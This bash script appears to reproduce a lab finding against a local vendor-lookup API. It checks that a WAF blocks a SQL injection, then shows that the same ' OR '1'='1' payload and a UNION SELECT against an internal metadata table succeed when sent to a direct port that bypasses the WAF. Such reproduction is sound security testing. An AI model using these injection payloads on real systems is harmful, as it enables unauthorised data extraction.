#!/usr/bin/env bash
set -euo pipefail

WAF_PORT="${LAB_WAF_PORT:-18080}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18081}"
TMP_BODY="$(mktemp)"
trap 'rm -f "$TMP_BODY"' EXIT

echo "=== [0] Readiness check (http://127.0.0.1:${WAF_PORT}/ready) ==="
READY_OK=0
for i in $(seq 1 20); do
  CODE="$(curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.1:${WAF_PORT}/ready" || true)"
  if [ "$CODE" = "200" ]; then
    READY_OK=1
    break
  fi
  sleep 1
done
if [ "$READY_OK" != "1" ]; then
  echo "ERROR: API/DB readiness check failed on port ${WAF_PORT}" >&2
  exit 1
fi
echo "READY: HTTP 200"
echo ""

assert_case() {
  local label="$1"
  local url="$2"
  local param="$3"
  local expected_code="$4"
  local py_check="$5"

  local got_code
  got_code="$(curl -sS -o "$TMP_BODY" -w '%{http_code}' -G "$url" --data-urlencode "account_code=${param}")"
  echo "=== ${label} ==="
  cat "$TMP_BODY"
  echo ""
  echo "HTTP_STATUS:${got_code}"
  if [ "$got_code" != "$expected_code" ]; then
    echo "ASSERTION FAILED (${label}): expected HTTP ${expected_code}, got ${got_code}" >&2
    exit 1
  fi
  python3 - "$TMP_BODY" "$py_check" <<'PY'
import json, sys
body = open(sys.argv[1], encoding="utf-8").read()
mode = sys.argv[2]
data = json.loads(body)
if mode == "normal_1":
    assert data["count"] == 1 and data["items"][0]["account_code"] == "101-000001", data
elif mode == "waf_403":
    assert data.get("error") == "blocked_by_waf", data
elif mode == "dump_10":
    assert data["count"] == 10, data
elif mode == "union_meta":
    ids = [it.get("login_id") for it in data.get("items", [])]
    assert "internal_api_note" in ids, data
else:
    raise AssertionError(f"unknown mode: {mode}")
PY
  echo ""
}

assert_case "[1] WAF経由(:${WAF_PORT})で正常な検索" \
  "http://127.0.0.1:${WAF_PORT}/api/v1/vendor/lookup" "101-000001" "200" "normal_1"

assert_case "[2] WAF経由(:${WAF_PORT})でSQLインジェクション送信 -> 403で遮断される" \
  "http://127.0.0.1:${WAF_PORT}/api/v1/vendor/lookup" "101-000001' OR '1'='1' -- " "403" "waf_403"

assert_case "[3] WAF非経由(:${DIRECT_PORT})へ直接SQLインジェクション送信 -> 全10件流出" \
  "http://127.0.0.1:${DIRECT_PORT}/api/v1/vendor/lookup" "101-000001' OR '1'='1' -- " "200" "dump_10"

assert_case "[4] WAF非経由(:${DIRECT_PORT})へUNION SELECT送信 -> 別テーブル(stg_internal_meta)の値を取得" \
  "http://127.0.0.1:${DIRECT_PORT}/api/v1/vendor/lookup" "' UNION SELECT 'META', meta_key, meta_value, '-', '-' FROM stg_internal_meta -- " "200" "union_meta"

echo "ALL REPRODUCTION CHECKS PASSED"
